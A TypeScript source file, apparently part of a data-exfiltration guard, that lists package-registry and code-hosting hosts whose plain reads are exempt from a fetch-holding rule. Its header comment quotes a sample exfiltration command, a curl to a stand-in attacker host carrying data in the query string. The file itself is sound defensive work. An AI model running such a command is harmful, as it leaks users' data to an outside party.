// src/exposure/platform-hosts.ts
// Shared platforms whose reads are not an exfiltration channel (fw#398 fix 2).
//
// Exfiltration through a fetch works only when the attacker can see the
// request (`curl https://evil.tld/?d=...`). A GET to the GitHub API, a
// registry lookup or a code search reaches the platform, and the owner of a
// repository or package cannot see who queried it or with what. So a plain
// fetch to one of these hosts is never held by the fetch rule after
// exposure. Sends are not affected: they are judged by destination and, on a
// git host, by repository (`gh gist create`, `gh issue create -R x/y` stay
// held).
//
// Exact hosts only. Hosts that serve content or keep logs a third party
// controls stay off: `*.github.io`, `*.gitlab.io`, raw.githubusercontent.com,
// gist.githubusercontent.com, `*.pages.dev`, `*.vercel.app`, S3 buckets.
export const PLATFORM_READ_HOSTS: ReadonlySet<string> = new Set([
  'github.com',
  'api.github.com',
  'gitlab.com',
  'bitbucket.org',
  'registry.npmjs.org',
  'registry.yarnpkg.com',
  'pypi.org',
  'files.pythonhosted.org',
  'crates.io',
  'index.crates.io',
  'rubygems.org',
  'proxy.golang.org',
]);

/** Is `dest` (`host:x`) a platform whose reads reveal nothing to a third party? */
export function isPlatformReadHost(dest: string): boolean {
  return dest.startsWith('host:') && PLATFORM_READ_HOSTS.has(dest.slice(5).toLowerCase());
}
